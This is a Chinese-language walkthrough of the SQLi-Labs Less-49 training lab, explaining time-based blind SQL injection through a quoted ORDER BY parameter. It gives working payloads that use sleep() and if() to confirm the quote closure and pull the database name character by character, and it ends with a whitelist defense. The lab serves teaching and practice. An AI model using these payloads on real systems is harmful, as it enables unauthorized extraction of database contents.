# SQLi-Labs Less-49 ORDER BY 时间盲注（单引号） 通关笔记

> L49 = L48 加了单引号。
>
> 时间盲注的套路完全一样，只是闭合变成 `'`。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLI-Labs |
| 关卡 | Less-49 (ORDER BY - Blind Based - String) |
| 地址 | `http://localhost/sqli-labs/Less-49/?sort=1` |
| 类型 | 字符型 + ORDER BY |
| 闭合 | `'` |
| 信号 | 响应时间 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM users ORDER BY '$id'";
```

---

## 三、我的解题步骤

### 步骤 1：确认闭合

```
?sort=1'
```

**报错（但页面不显示，靠后续操作验证）。**

```
?sort=1' and sleep(2) -- 
```

**实测：响应 26 秒。**

**说明闭合是 `'`。**

### 步骤 2：条件控制

```
?sort=1' and if(1=1,sleep(2),0) --      →  26 秒
?sort=1' and if(1=2,sleep(2),0) --      →  0.02 秒
```

### 步骤 3：问库名

```
?sort=1' and if(length(database())=8,sleep(2),0) -- 
?sort=1' and if(ascii(substr(database(),1,1))=115,sleep(2),0) -- 
```

---

## 四、原理分析

### 4.1 为什么 26 秒

**和 L48 一样：`ORDER BY` 后的表达式对每行求值。**

**13 行 × 2 秒 = 26 秒。**

### 4.2 和 L48 的差别

| | L48 | **L49** |
| --- | --- | --- |
| 写法 | `ORDER BY $id` | `ORDER BY '$id'` |
| 闭合 | 无 | `'` |
| 手法 | 时间盲注 | 时间盲注 |

**只差引号。**

---

## 五、踩坑

### 坑 1：忘了 `'`

**会报错。**

### 坑 2：忘了 `-- ` 的空格

**注释不生效。**

### 坑 3：sleep 秒数设太大

**26 秒已经很久了，别设 5 秒（65 秒）。**

---

## 六、防御

```php
$allow = ['1', '2', '3'];
if (!in_array($sort, $allow, true)) {
    $sort = '1';
}
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 信号 | 时间 |
| payload | `?sort=1' and if(条件,sleep(2),0) -- ` |

**一句话**：

> **L49 = L48 多一个引号，其余照抄。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
